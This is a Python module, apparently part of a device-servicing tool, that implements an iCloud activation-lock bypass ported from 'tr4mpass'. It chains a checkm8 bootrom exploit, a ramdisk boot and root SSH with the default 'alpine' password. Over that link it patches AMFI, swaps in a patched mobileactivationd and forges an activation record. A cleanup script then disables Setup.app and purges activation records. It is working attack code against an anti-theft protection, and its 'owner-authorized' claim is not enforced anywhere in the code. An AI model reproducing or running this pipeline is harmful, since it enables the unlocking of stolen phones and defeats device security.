"""Native iCloud activation-lock unlock flow (tr4mpass Path A / Path B port).

The two owner-authorized research flows implemented by tr4mpass are ported
here as testable Python orchestration with a small :class:`NativeUnlockRuntime`
boundary around the native USB/usbmux/SSH transports already present in
TurboFlash:

* **Path A (A5-A11, checkm8)**: DFU checkm8 exploit -> PWND verification ->
  iBSS/iBEC/DeviceTree/TrustCache/ramdisk upload + bootx -> SSH jailbreak
  (rw mount, AFMI patch, mobileactivationd replacement) -> activation record
  build/submit -> AFC2 deletescript cleanup -> activation state verification.
* **Path B (A12+, session activation)**: DFU_ABORT to recovery mode ->
  serial-number identity marker via iBoot setenv/saveenv -> reboot to normal
  iOS -> cellular/WiFi signal detection -> drmHandshake (offline local
  response or online Albert) -> CreateTunnel1ActivationInfoRequest ->
  HandleActivationInfoWithSessionRequest -> AFC2 deletescript -> verify.

The online activation flow (Albert drmHandshake + deviceActivation) and the
inspect-only IngestBody/drmHandshake probe from tr4mpass are included as well.

Everything is owner-authorized device servicing; no credentials are
collected, and the online Albert endpoints are contacted only when explicitly
selected (Path B session_mode=online or the online activation operation).
"""
from __future__ import annotations

import base64
import contextlib
import copy
import json
import plistlib
import time
import urllib.error
import urllib.parse
import urllib.request
from collections.abc import Callable, Iterator
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec

from turboflash.core.settings import Settings
from turboflash.device import apple_mux, apple_native, apple_usb
from turboflash.device.apple_chip_db import ChipInfo, chip_lookup, chip_name

# ---------------------------------------------------------------------------
# Constants (ported from tr4mpass)
# ---------------------------------------------------------------------------

ALBERT_DRM_HANDSHAKE_URL = "https://albert.apple.com/deviceservices/drmHandshake"
ALBERT_DEVICE_ACTIVATION_URL = "https://albert.apple.com/deviceservices/deviceActivation"
ACTIVATION_USER_AGENT = "iOS Device Activator (MobileActivation-592.103.2)"
CONTENT_TYPE_APPLE_PLIST = "application/x-apple-plist"
CONTENT_TYPE_URLENCODED = "application/x-www-form-urlencoded"
HTTP_TIMEOUT_SECS = 30.0
BASEBAND_WAIT_COUNT = 90

PWND_MARKER = " PWND:[checkm8]"
MAD_REMOTE_PATH = "/mnt1/usr/libexec/mobileactivationd"
MAD_BACKUP_CMD = f"cp {MAD_REMOTE_PATH} {MAD_REMOTE_PATH}.bak"
MAD_CHMOD_CMD = f"chmod 755 {MAD_REMOTE_PATH}"
MAD_CHOWN_CMD = f"chown 0:0 {MAD_REMOTE_PATH}"
MAD_VERIFY_CMD = f"stat -c '%a %U:%G' {MAD_REMOTE_PATH}"
JBINIT_DEFAULT_CMD = "/usr/bin/jbinit --patch-amfi /mnt1/usr/lib/dyld"
DEFAULT_SSH_HOST = "127.0.0.1"
DEFAULT_SSH_PORT = 2222
DEFAULT_SSH_USER = "root"
DEFAULT_SSH_PASSWORD = "alpine"
DEFAULT_RAMDISK_TIMEOUT = 120.0
DEFAULT_RECOVERY_WAIT = 60.0
DEFAULT_NORMAL_WAIT = 90.0

SETUP_APP_PATH = "/Applications/Setup.app"
SETUP_APP_BAK = "/Applications/Setup.app.bak"
PURPLEBUDDY_PLIST = "/private/var/mobile/Library/Preferences/com.apple.purplebuddy.plist"
ACT_RECORDS_ROOT = "/var/root/Library/Lockdown/activation_records"
ACT_RECORDS_MOBILE = "/var/mobile/Library/mad/activation_records"
CACHE_DIR_PURPLEBUDDY = "/var/mobile/Library/Caches/com.apple.purplebuddy"
PURPLEBUDDY_XML = (
    b'<?xml version="1.0" encoding="UTF-8"?>\n'
    b'<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
    b'"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
    b'<plist version="1.0">\n'
    b"<dict>\n"
    b"  <key>SetupDone</key><true/>\n"
    b"  <key>SetupFinishedAllSteps</key><true/>\n"
    b"  <key>SetupVersion</key><integer>1</integer>\n"
    b"</dict>\n"
    b"</plist>\n"
)

RAMDISK_IMAGE_CANDIDATES: dict[str, tuple[str, ...]] = {
    "ibss": ("iBSS.img4", "iBSS.dfu", "ibss.img4"),
    "ibec": ("iBEC.img4", "iBEC.dfu", "ibec.img4"),
    "devicetree": ("DeviceTree.img4", "devicetree.img4", "DeviceTree.dfu"),
    "trustcache": ("trustcache.img4", "TrustCache.img4", "trustcache", "TrustCache.dfu"),
    "ramdisk": ("ramdisk.img4", "ramdisk.dmg", "ramdisk.dfu"),
}
REQUIRED_RAMDISK_KEYS = ("ibss", "ibec", "devicetree", "ramdisk")
OPTIONAL_RAMDISK_KEYS = ("trustcache",)

SIGNAL_NONE = "none"
SIGNAL_GSM = "gsm"
SIGNAL_MEID = "meid"
SIGNAL_DUAL = "dual"


class UnlockError(RuntimeError):
    """Unlock-flow orchestration/transport failure."""


# ---------------------------------------------------------------------------
# Device model / helpers
# ---------------------------------------------------------------------------

@dataclass
class UnlockDevice:
    cpid: int = 0
    ecid: int = 0
    udid: str = ""
    product_type: str = ""
    ios_version: str = ""
    build_version: str = ""
    serial: str = ""
    imei: str = ""
    meid: str = ""
    hardware_model: str = ""
    device_name: str = ""
    activation_state: str = ""
    chip_id: str = ""
    is_dfu_mode: bool = False
    pwnd: str = ""

    @property
    def chip(self) -> ChipInfo | None:
        return chip_lookup(self.cpid) if self.cpid else None

    @property
    def chip_name(self) -> str:
        return chip_name(self.cpid) if self.cpid else "Unknown"

    @property
    def checkm8_vulnerable(self) -> bool:
        chip = self.chip
        return bool(chip and chip.checkm8_vulnerable)


def parse_hex_int(value: str | int | None) -> int:
    if isinstance(value, int):
        return value
    text = (value or "").strip().lower()
    if text.startswith("0x"):
        text = text[2:]
    if not text:
        return 0
    try:
        return int(text, 16)
    except ValueError:
        return 0


def device_from_values(values: dict[str, Any], *, is_dfu: bool = False) -> UnlockDevice:
    """Build an UnlockDevice from lockdownd or DFU info dictionaries."""
    def value(key: str) -> str:
        raw = values.get(key, "")
        return "" if raw is None else str(raw).strip()

    cpid = parse_hex_int(value("CPID"))
    if not cpid:
        try:
            cpid = int(value("ChipID") or "0", 0) if value("ChipID") else 0
        except ValueError:
            cpid = 0
    ecid = parse_hex_int(value("ECID")) if value("ECID") else 0
    if not ecid and value("UniqueChipID"):
        ecid = parse_hex_int(value("UniqueChipID")) if "0x" in value("UniqueChipID").lower() else 0
        if not ecid:
            try:
                ecid = int(value("UniqueChipID"), 10)
            except ValueError:
                ecid = 0
    return UnlockDevice(
        cpid=cpid,
        ecid=ecid,
        udid=value("UniqueDeviceID") or value("UDID"),
        product_type=value("ProductType") or value("PRODUCT") or value("PRODUCT_TYPE"),
        ios_version=value("ProductVersion"),
        build_version=value("BuildVersion"),
        serial=value("SerialNumber") or value("SERIAL") or value("SRNM"),
        imei=value("InternationalMobileEquipmentIdentity") or value("IMEI"),
        meid=value("MobileEquipmentIdentifier") or value("MEID"),
        hardware_model=value("HardwareModel") or value("MODEL"),
        device_name=value("DeviceName"),
        activation_state=value("ActivationState"),
        chip_id=str(cpid) if cpid else value("ChipID"),
        is_dfu_mode=is_dfu,
        pwnd=value("PWND") or ("checkm8" if "PWND:" in value("SERIAL") else ""),
    )


def apply_id_overrides(dev: UnlockDevice, cpid: str = "", ecid: str = "") -> list[str]:
    """Apply manual CPID/ECID overrides only when the device value is 0."""
    notes: list[str] = []
    if cpid:
        override_cpid = parse_hex_int(cpid)
        if override_cpid:
            if dev.cpid == 0:
                dev.cpid = override_cpid
                notes.append(f"CPID overridden: 0x{dev.cpid:04X}")
            else:
                notes.append(f"CPID already detected (0x{dev.cpid:04X}), ignoring --cpid override")
    if ecid:
        override_ecid = parse_hex_int(ecid)
        if override_ecid:
            if dev.ecid == 0:
                dev.ecid = override_ecid
                notes.append(f"ECID overridden: 0x{dev.ecid:X}")
            else:
                notes.append(f"ECID already detected (0x{dev.ecid:X}), ignoring --ecid override")
    return notes


# ---------------------------------------------------------------------------
# Chip/path eligibility
# ---------------------------------------------------------------------------

def select_unlock_path(dev: UnlockDevice, force: str = "auto") -> str:
    """Return 'path_a', 'path_b' or '' (no eligible module)."""
    key = (force or "auto").strip().lower().replace("-", "_")
    if key in {"a", "path_a"}:
        return "path_a"
    if key in {"b", "path_b"}:
        return "path_b"
    if not dev.is_dfu_mode:
        return ""
    chip = chip_lookup(dev.cpid)
    if chip is None:
        return ""
    return "path_a" if chip.checkm8_vulnerable else "path_b"


def build_unlock_plan(dev: UnlockDevice, force: str = "auto") -> dict[str, Any]:
    chip = chip_lookup(dev.cpid) if dev.cpid else None
    path = select_unlock_path(dev, force)
    reasons: list[str] = []
    if force and force.strip().lower() not in {"", "auto"} and path:
        reasons.append(f"path forced: {path}")
    elif not dev.is_dfu_mode:
        reasons.append("device is not in DFU mode (both paths require DFU)")
    elif chip is None:
        reasons.append(f"CPID 0x{dev.cpid:04X} is not in the chip database"
                       if dev.cpid else "CPID unknown (try --cpid override)")
    elif chip.checkm8_vulnerable:
        reasons.append(f"{chip.name} is checkm8-vulnerable -> Path A")
    else:
        reasons.append(f"{chip.name} is not checkm8-vulnerable -> Path B")
    return {
        "path": path,
        "force": (force or "auto").strip().lower() or "auto",
        "reasons": reasons,
        "cpid": f"0x{dev.cpid:04x}" if dev.cpid else "",
        "chip": chip.name if chip else "",
        "chip_marketing": chip.marketing if chip else "",
        "checkm8_vulnerable": bool(chip and chip.checkm8_vulnerable),
        "is_dfu_mode": dev.is_dfu_mode,
        "pwnd": dev.pwnd,
        "signal": signal_info(dev),
    }


# ---------------------------------------------------------------------------
# Signal detection (bypass/signal.c)
# ---------------------------------------------------------------------------

def signal_detect_type(dev: UnlockDevice) -> str:
    has_imei = bool(dev.imei.strip())
    has_meid = bool(dev.meid.strip())
    if has_meid and has_imei:
        return SIGNAL_DUAL
    if has_meid:
        return SIGNAL_MEID
    if has_imei:
        return SIGNAL_GSM
    return SIGNAL_NONE


def signal_can_preserve(dev: UnlockDevice) -> bool:
    return signal_detect_type(dev) != SIGNAL_NONE


def signal_get_carrier_id(dev: UnlockDevice) -> str:
    if dev.meid.strip():
        return dev.meid.strip()
    if dev.imei.strip():
        return dev.imei.strip()
    raise UnlockError("No carrier ID available (WiFi-only device)")


def signal_info(dev: UnlockDevice) -> dict[str, Any]:
    signal_type = signal_detect_type(dev)
    labels = {
        SIGNAL_NONE: "WiFi-only (no cellular)",
        SIGNAL_GSM: "GSM (IMEI only)",
        SIGNAL_MEID: "CDMA (MEID only)",
        SIGNAL_DUAL: "Dual (IMEI + MEID)",
    }
    preserve = signal_can_preserve(dev)
    return {
        "type": signal_type,
        "label": labels.get(signal_type, "unknown"),
        "imei": dev.imei if dev.imei.strip() else "(none)",
        "meid": dev.meid if dev.meid.strip() else "(none)",
        "can_preserve": preserve,
        "carrier_id": signal_get_carrier_id(dev) if preserve else "",
    }


# ---------------------------------------------------------------------------
# Plist / signing / activation record builders (activation/record.c, signer.c)
# ---------------------------------------------------------------------------

def serialize_plist_xml(value: Any) -> bytes:
    try:
        return plistlib.dumps(value, fmt=plistlib.FMT_XML)
    except Exception as exc:
        raise UnlockError(f"plist serialization failed: {exc}") from exc


def parse_plist_bytes(raw: bytes) -> Any:
    try:
        return plistlib.loads(raw)
    except Exception as exc:
        raise UnlockError(f"invalid plist payload: {exc}") from exc


def signer_ecdsa_sign(key_path: str | Path, data: bytes) -> bytes:
    """ECDSA P-256 + SHA-256, DER-encoded signature (OpenSSL EVP_DigestSign)."""
    try:
        key = serialization.load_pem_private_key(Path(key_path).read_bytes(), password=None)
    except Exception as exc:
        raise UnlockError(f"cannot load signing key {key_path}: {exc}") from exc
    if not isinstance(key, ec.EllipticCurvePrivateKey):
        raise UnlockError(f"signing key {key_path} is not an EC private key")
    if key.curve.name != "secp256r1":
        raise UnlockError(f"signing key {key_path} is not a P-256 key")
    return key.sign(data, ec.ECDSA(hashes.SHA256()))


def signer_ecdsa_verify(public_key_pem_or_path: str | Path | bytes, data: bytes,
                        signature: bytes) -> bool:
    try:
        if isinstance(public_key_pem_or_path, (str, Path)):
            raw = Path(public_key_pem_or_path).read_bytes()
        else:
            raw = bytes(public_key_pem_or_path)
        try:
            key = serialization.load_pem_public_key(raw)
        except Exception:
            key = serialization.load_pem_private_key(raw, password=None).public_key()
        if not isinstance(key, ec.EllipticCurvePublicKey):
            raise UnlockError("verification key is not an EC public key")
        key.verify(signature, data, ec.ECDSA(hashes.SHA256()))
        return True
    except InvalidSignature:
        return False
    except UnlockError:
        raise
    except Exception:
        return False


def build_account_token(dev: UnlockDevice) -> bytes:
    text = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" '
        '"http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n'
        '<plist version="1.0">\n'
        "<dict>\n"
        "  <key>InStoreActivation</key>\n"
        "  <false/>\n"
        "  <key>IMEI</key>\n"
        f"  <string>{dev.imei}</string>\n"
        "  <key>MEID</key>\n"
        f"  <string>{dev.meid}</string>\n"
        "  <key>SerialNumber</key>\n"
        f"  <string>{dev.serial}</string>\n"
        "  <key>UniqueDeviceID</key>\n"
        f"  <string>{dev.udid}</string>\n"
        "  <key>ProductType</key>\n"
        f"  <string>{dev.product_type}</string>\n"
        "</dict>\n"
        "</plist>"
    )
    return text.encode("utf-8")


def build_activation_record(dev: UnlockDevice, *, certs: dict[str, bytes] | None = None,
                            signing_key_path: str = "", a12: bool = False) -> dict[str, Any]:
    """Build the standard (Path A) or A12+ session activation record plist."""
    certs = certs or {}
    token = build_account_token(dev)
    record: dict[str, Any] = {}
    record["AccountToken"] = token
    record["AccountTokenCertificate"] = bytes(certs.get("AccountTokenCertificate") or b"")
    if signing_key_path:
        record["AccountTokenSignature"] = signer_ecdsa_sign(signing_key_path, token)
    else:
        record["AccountTokenSignature"] = b""
    record["DeviceCertificate"] = bytes(certs.get("DeviceCertificate") or b"")
    # SEP-sealed fields are unavailable without a Secure Enclave compromise:
    # empty placeholders exactly as in tr4mpass activation/record.c.
    record["FairPlayKeyData"] = b""
    record["UniqueDeviceCertificate"] = bytes(certs.get("UniqueDeviceCertificate") or b"")
    record["ack-received"] = True
    record["unbrick"] = True
    if a12:
        record["ECID"] = str(dev.ecid)
        record["HardwareModel"] = dev.hardware_model
        record["ChipID"] = int(dev.cpid)
        record["RKCData"] = b""
        record["SepNonce"] = b""
        record["SessionMode"] = True
    return record


def record_to_xml(record: dict[str, Any]) -> bytes:
    return serialize_plist_xml(record)


# ---------------------------------------------------------------------------
# drmHandshake session helpers (activation/session.c, session_online.c)
# ---------------------------------------------------------------------------

def build_offline_handshake(dev: UnlockDevice, session_info: dict[str, Any]) -> dict[str, Any]:
    """Construct the offline drmHandshake response (echoes HandshakeRequestMessage)."""
    if not isinstance(session_info, dict):
        raise UnlockError("session info is not a dictionary plist")
    hrm = session_info.get("HandshakeRequestMessage")
    return {
        "FDRBlob": b"",
        "SUInfo": {},
        "HandshakeResponseMessage": copy.deepcopy(hrm) if hrm is not None else b"",
        "serverKP": b"",
        "UniqueDeviceID": dev.udid,
    }


def append_baseband_wait(handshake_response: dict[str, Any]) -> dict[str, Any]:
    updated = copy.deepcopy(handshake_response)
    updated["BasebandWaitCount"] = BASEBAND_WAIT_COUNT
    return updated


def http_post_raw(url: str, body: bytes, content_type: str, *,
                  timeout: float = HTTP_TIMEOUT_SECS,
                  headers: dict[str, str] | None = None) -> bytes:
    request_headers = {
        "Content-Type": content_type,
        "Accept": "application/xml",
        "User-Agent": ACTIVATION_USER_AGENT,
    }
    if headers:
        request_headers.update(headers)
    req = urllib.request.Request(url, data=body, method="POST", headers=request_headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            status = getattr(resp, "status", 200)
            payload = resp.read()
    except urllib.error.HTTPError as exc:
        detail = exc.read()[:200] if hasattr(exc, "read") else b""
        raise UnlockError(f"HTTP {exc.code} from {url}: {detail!r}") from exc
    except urllib.error.URLError as exc:
        raise UnlockError(f"HTTP request to {url} failed: {exc.reason}") from exc
    if status != 200:
        raise UnlockError(f"HTTP {status} from {url}")
    return payload


def online_drm_handshake(session_info: dict[str, Any], *,
                         post: Callable[..., bytes] = http_post_raw) -> dict[str, Any]:
    xml = serialize_plist_xml(session_info)
    raw = post(ALBERT_DRM_HANDSHAKE_URL, xml, CONTENT_TYPE_APPLE_PLIST)
    parsed = parse_plist_bytes(raw)
    if not isinstance(parsed, dict):
        raise UnlockError("drmHandshake response is not a plist dictionary")
    return parsed


def online_device_activation(activation_info: dict[str, Any], *,
                             post: Callable[..., bytes] = http_post_raw) -> dict[str, Any]:
    xml = serialize_plist_xml(activation_info)
    encoded = urllib.parse.quote_from_bytes(xml, safe="")
    body = b"activation-info=" + encoded.encode("ascii")
    raw = post(ALBERT_DEVICE_ACTIVATION_URL, body, CONTENT_TYPE_URLENCODED)
    parsed = parse_plist_bytes(raw)
    if not isinstance(parsed, dict):
        raise UnlockError("deviceActivation response is not a plist dictionary")
    return parsed


def extract_ingest_body(session_info: dict[str, Any]) -> dict[str, Any]:
    """Decode session_info['CollectionBlob'] and pull out IngestBody fields."""
    blob = session_info.get("CollectionBlob") if isinstance(session_info, dict) else None
    report: dict[str, Any] = {"collection_blob_size": len(blob) if isinstance(blob, (bytes, bytearray)) else 0,
                              "collection_blob_keys": [], "ingest_body_present": False,
                              "ingest_fields": {}}
    if not isinstance(blob, (bytes, bytearray)) or not blob:
        return report
    try:
        cb_plist = plistlib.loads(bytes(blob))
    except Exception:
        return report
    if not isinstance(cb_plist, dict):
        return report
    report["collection_blob_keys"] = sorted(str(k) for k in cb_plist)
    ingest = cb_plist.get("IngestBody")
    if ingest is None:
        return report
    if isinstance(ingest, (bytes, bytearray)):
        ingest_text = bytes(ingest).decode("utf-8", errors="replace")
    elif isinstance(ingest, str):
        ingest_text = ingest
    else:
        ingest_text = str(ingest)
    report["ingest_body_present"] = True
    report["ingest_body_size"] = len(ingest_text)
    fields: dict[str, Any] = {}
    try:
        parsed = json.loads(ingest_text)
        if isinstance(parsed, dict):
            for key, value in parsed.items():
                if isinstance(value, str) and len(value) > 80:
                    fields[str(key)] = f"[{len(value)} bytes, first 16: {value[:16]}...]"
                else:
                    fields[str(key)] = value
    except Exception:
        # Best-effort key/value scan for non-JSON IngestBody text.
        import re
        for match in re.finditer(r'"([^"]+)"\s*:\s*("(?:[^"\\]|\\.)*"|[^,}\s]+)', ingest_text):
            fields[match.group(1)] = match.group(2).strip('"')
    report["ingest_fields"] = fields
    return report


def probe_albert(session_info: dict[str, Any], *,
                 post: Callable[..., bytes] = http_post_raw) -> dict[str, Any]:
    """tr4mpass --probe-albert: IngestBody dump + drmHandshake only."""
    report = extract_ingest_body(session_info)
    hrm = session_info.get("HandshakeRequestMessage") if isinstance(session_info, dict) else None
    report["handshake_request_message_size"] = len(hrm) if isinstance(hrm, (bytes, bytearray)) else 0
    xml = serialize_plist_xml(session_info)
    report["request_xml_size"] = len(xml)
    raw = post(ALBERT_DRM_HANDSHAKE_URL, xml, CONTENT_TYPE_APPLE_PLIST)
    report["response_size"] = len(raw)
    try:
        response = plistlib.loads(raw)
    except Exception:
        report["response_parsed"] = False
        return report
    report["response_parsed"] = True
    if isinstance(response, dict):
        report["response_keys"] = [
            {"key": str(key), "type": type(value).__name__} for key, value in response.items()
        ]
    return report


# ---------------------------------------------------------------------------
# AFC2 deletescript cleanup (bypass/deletescript.c)
# ---------------------------------------------------------------------------

def _purge_directory(afc: Any, dir_path: str, log: Callable[[str], None]) -> int:
    try:
        entries = list(afc.listdir(dir_path))
    except Exception:
        log(f"[deletescript] Directory '{dir_path}' not accessible (may not exist)")
        return 0
    removed = 0
    for entry in entries:
        if entry in (".", ".."):
            continue
        full_path = f"{dir_path}/{entry}"
        try:
            if afc.remove(full_path):
                removed += 1
            else:
                log(f"[deletescript] Could not remove: {full_path}")
        except Exception as exc:
            log(f"[deletescript] Could not remove {full_path}: {exc}")
    return removed


def run_deletescript(afc: Any, *, log: Callable[[str], None] | None = None) -> dict[str, Any]:
    """Run the post-bypass cleanup against an AFC2 client."""
    log = log or (lambda _m: None)
    report: dict[str, Any] = {
        "ok": False,
        "setup_app_found": False,
        "setup_app_renamed": False,
        "purplebuddy_written": False,
        "purged_records": 0,
        "cleared_caches": 0,
        "errors": [],
    }
    # 1. Rename Setup.app -> Setup.app.bak (reversible), like the C flow.
    try:
        if afc.exists(SETUP_APP_PATH):
            report["setup_app_found"] = True
            afc.rename(SETUP_APP_PATH, SETUP_APP_BAK)
            report["setup_app_renamed"] = True
            log("[deletescript] Renamed Setup.app -> Setup.app.bak")
        else:
            log("[deletescript] Setup.app not found (already removed?)")
    except Exception as exc:
        report["errors"].append(f"rename Setup.app: {exc}")
        log(f"[deletescript] Failed to rename Setup.app: {exc}")

    # 2. Write the minimal purplebuddy plist marking setup complete.
    try:
        afc.set_file_contents(PURPLEBUDDY_PLIST, PURPLEBUDDY_XML)
        report["purplebuddy_written"] = True
        log("[deletescript] Set SetupDone=true")
    except Exception as exc:
        report["errors"].append(f"write purplebuddy plist: {exc}")
        log(f"[deletescript] Failed to write purplebuddy plist: {exc}")

    # 3. Purge activation records (best effort; missing dirs are fine).
    purged = 0
    for directory in (ACT_RECORDS_ROOT, ACT_RECORDS_MOBILE):
        purged += _purge_directory(afc, directory, log)
    report["purged_records"] = purged
    log(f"[deletescript] Purged {purged} activation record(s)")

    # 4. Clear purplebuddy caches.
    report["cleared_caches"] = _purge_directory(afc, CACHE_DIR_PURPLEBUDDY, log)
    log(f"[deletescript] Cleared {report['cleared_caches']} cache entries")

    report["ok"] = not report["errors"]
    if report["ok"]:
        log("[deletescript] Completed successfully")
    else:
        log(f"[deletescript] Completed with {len(report['errors'])} error(s)")
    return report


# ---------------------------------------------------------------------------
# Ramdisk image resolution
# ---------------------------------------------------------------------------

def resolve_ramdisk_images(ramdisk_dir: str | Path, product_type: str = "",
                           overrides: dict[str, str] | None = None) -> dict[str, str]:
    """Resolve iBSS/iBEC/DeviceTree/TrustCache/ramdisk paths.

    Explicit *overrides* win. Blank entries fall back to
    ``<ramdisk_dir>/<product_type>/<candidate>``.
    """
    overrides = overrides or {}
    root = Path(ramdisk_dir) / product_type if product_type else Path(ramdisk_dir)
    resolved: dict[str, str] = {}
    for key, candidates in RAMDISK_IMAGE_CANDIDATES.items():
        override = str(overrides.get(key, "") or "").strip()
        if override:
            resolved[key] = override
            continue
        found = ""
        for candidate in candidates:
            path = root / candidate
            if path.is_file():
                found = str(path)
                break
        resolved[key] = found
    return resolved


def missing_ramdisk_images(images: dict[str, str]) -> list[str]:
    missing: list[str] = []
    for key in REQUIRED_RAMDISK_KEYS:
        path = images.get(key, "")
        if not path:
            missing.append(f"{key} (not configured)")
        elif not Path(path).is_file():
            missing.append(f"{key} ({path} not found)")
        elif Path(path).stat().st_size <= 0:
            missing.append(f"{key} ({path} is empty)")
    trustcache = images.get("trustcache", "")
    if trustcache and (not Path(trustcache).is_file() or Path(trustcache).stat().st_size <= 0):
        missing.append(f"trustcache ({trustcache} not found/empty)")
    return missing


# ---------------------------------------------------------------------------
# Path A / Path B / online orchestration
# ---------------------------------------------------------------------------

def _check_cancel(cancel: Callable[[], bool] | None) -> None:
    if cancel is not None and cancel():
        raise UnlockError("Cancelled.")


def ssh_jailbreak_steps(runtime: Any, options: dict[str, Any],
                        log: Callable[[str], None]) -> None:
    """SSH mount/AFMI/verify steps (bypass/path_a_ssh.c)."""
    port = int(options.get("ssh_port") or DEFAULT_SSH_PORT)
    timeout = float(options.get("ssh_timeout") or 45.0)

    def run_required(label: str, command: str) -> None:
        log(f"path_a_ssh: exec [{label}] {command}")
        rc, out, err = runtime.ssh_run(port, command, timeout=timeout)
        if rc != 0:
            raise UnlockError(f"path_a_ssh: [{label}] returned exit={rc} "
                              f"({(out or err).strip()[:200]})")

    apfs_rc, _out, _err = runtime.ssh_run(
        port, "/sbin/mount -u -w -t apfs /dev/disk0s1s1 /mnt1", timeout=timeout)
    hfs_rc = 1
    if apfs_rc != 0:
        hfs_rc, _out, _err = runtime.ssh_run(
            port, "/sbin/mount -u -w -t hfs /dev/disk0s1s1 /mnt1", timeout=timeout)
    if apfs_rc != 0 and hfs_rc != 0:
        raise UnlockError(f"path_a_ssh: mount failed (apfs={apfs_rc}, hfs={hfs_rc})")

    try:
        runtime.ssh_run(port, "/usr/bin/nvram auto-boot=false", timeout=timeout)
    except Exception as exc:
        log(f"path_a_ssh: nvram advisory command failed (continuing): {exc}")

    jbinit_cmd = str(options.get("jbinit_patcher", "") or JBINIT_DEFAULT_CMD)
    run_required("amfi-patch", jbinit_cmd)
    run_required("verify-mad", f"ls -la {MAD_REMOTE_PATH}")


def replace_mobileactivationd(runtime: Any, options: dict[str, Any],
                              log: Callable[[str], None]) -> None:
    """Upload a patched mobileactivationd and verify its mode/ownership."""
    patched = str(options.get("patched_mad", "") or "").strip()
    if not patched:
        raise UnlockError("path_a_ssh: patched mobileactivationd path is not set (patched_mad=...)")
    patched_path = Path(patched)
    if not patched_path.is_file():
        raise UnlockError(f"path_a_ssh: patched mad '{patched}' is missing or not a file")
    port = int(options.get("ssh_port") or DEFAULT_SSH_PORT)
    timeout = float(options.get("ssh_timeout") or 45.0)

    def run_required(label: str, command: str) -> None:
        rc, out, err = runtime.ssh_run(port, command, timeout=timeout)
        if rc != 0:
            raise UnlockError(f"path_a_ssh: [{label}] returned exit={rc} "
                              f"({(out or err).strip()[:200]})")

    run_required("backup-mad", MAD_BACKUP_CMD)
    log(f"path_a_ssh: uploading '{patched}' -> '{MAD_REMOTE_PATH}'")
    runtime.ssh_upload(port, str(patched_path), MAD_REMOTE_PATH, 0o755)
    run_required("chmod-mad", MAD_CHMOD_CMD)
    run_required("chown-mad", MAD_CHOWN_CMD)
    rc, out, err = runtime.ssh_run(port, MAD_VERIFY_CMD, timeout=timeout)
    if rc != 0 or "755" not in out:
        raise UnlockError(f"path_a_ssh: mode verification failed: rc={rc} output={out!r} {err!r}")
    log(f"path_a_ssh: verified mad stat: {out.strip()}")


def _extract_certs_safely(runtime: Any, udid: str, log: Callable[[str], None]) -> dict[str, bytes]:
    try:
        certs = runtime.extract_certificates(udid or None)
        if certs:
            log("Fetched live device certificates: " + ", ".join(sorted(certs)))
        return certs or {}
    except Exception as exc:
        log(f"Live certificate extraction unavailable (using empty placeholders): {exc}")
        return {}


def verify_activation_state(runtime: Any, udid: str, log: Callable[[str], None]) -> tuple[bool, str]:
    state = ""
    try:
        state = str(runtime.activation_state(udid or None) or "").strip()
    except Exception as exc:
        raise UnlockError(f"failed to query activation state: {exc}") from exc
    activated = state.lower() == "activated"
    if activated:
        log(f"Activation state verified: {state}")
    else:
        log(f"Activation state is not Activated: {state or '(empty)'}")
    return activated, state


def run_path_a(runtime: Any, dev: UnlockDevice, options: dict[str, Any], *,
               log: Callable[[str], None] | None = None,
               progress: Callable[[int, str], None] | None = None,
               cancel: Callable[[], bool] | None = None) -> dict[str, Any]:
    """Run the full A5-A11 checkm8 Path A unlock pipeline."""
    log = log or (lambda _m: None)
    progress = progress or (lambda _p, _m: None)
    report: dict[str, Any] = {"path": "path_a", "steps": [], "ok": False,
                              "device": asdict(dev), "chip": dev.chip_name}
    images = options.get("images") or {}
    missing = missing_ramdisk_images(images)
    if missing:
        raise UnlockError("path_a: missing ramdisk inputs: " + ", ".join(missing))
    patched_mad = str(options.get("patched_mad", "") or "").strip()
    if not patched_mad or not Path(patched_mad).is_file():
        raise UnlockError("path_a: patched mobileactivationd is missing (patched_mad=...)")

    def step(name: str, pct: int, message: str) -> None:
        _check_cancel(cancel)
        report["steps"].append(name)
        progress(pct, message)
        log(f"path_a: [{len(report['steps'])}/8] {message}")

    # [1/8] checkm8 exploit + [2/8] PWND verification.
    step("checkm8", 5, "Delivering checkm8 exploit")
    if not runtime.pwn_dfu(log=log, timeout=float(options.get("pwn_timeout") or 75.0)):
        raise UnlockError("path_a: checkm8 exploit failed")
    step("verify_pwnd", 15, "Verifying pwned DFU state")
    if not runtime.verify_pwnd(timeout=8.0):
        raise UnlockError("path_a: device not in pwned DFU state (PWND marker missing)")

    # [3/8] Ramdisk upload/boot.
    step("ramdisk", 20, "Loading ramdisk")
    timeout = float(options.get("ramdisk_timeout") or DEFAULT_RAMDISK_TIMEOUT)
    runtime.load_ramdisk(images, ssh_port=int(options.get("ssh_port") or DEFAULT_SSH_PORT),
                         timeout=timeout, log=log, progress=progress, cancel=cancel)

    # [4/8] SSH jailbreak + [5/8] mobileactivationd replacement.
    step("jailbreak", 45, "Applying jailbreak kernel patches")
    ssh_jailbreak_steps(runtime, options, log)
    step("replace_mad", 55, "Replacing mobileactivationd")
    replace_mobileactivationd(runtime, options, log)

    # [6/8] Activation record build/submit.
    step("activate", 68, "Submitting activation record")
    udid = dev.udid or str(options.get("udid", "") or "")
    certs = _extract_certs_safely(runtime, udid, log)
    record = build_activation_record(
        dev, certs=certs,
        signing_key_path=str(options.get("signing_key", "") or ""), a12=False)
    report["activation_record_keys"] = sorted(record)
    runtime.submit_activation_record(record, dev)

    # [7/8] deletescript cleanup over AFC2.
    step("deletescript", 80, "Running deletescript cleanup")
    with runtime.afc2(udid or None) as afc:
        cleanup = run_deletescript(afc, log=log)
    report["deletescript"] = cleanup
    if not cleanup["ok"]:
        raise UnlockError("path_a: deletescript cleanup failed: " + "; ".join(cleanup["errors"]))

    # [8/8] Activation state verification.
    step("verify", 92, "Verifying activation state")
    activated, state = verify_activation_state(runtime, udid, log)
    report["activation_state"] = state
    report["activated"] = activated
    if not activated:
        raise UnlockError(f"path_a: bypass completed but device is NOT activated (state={state!r})")
    report["ok"] = True
    progress(100, "Path A unlock complete")
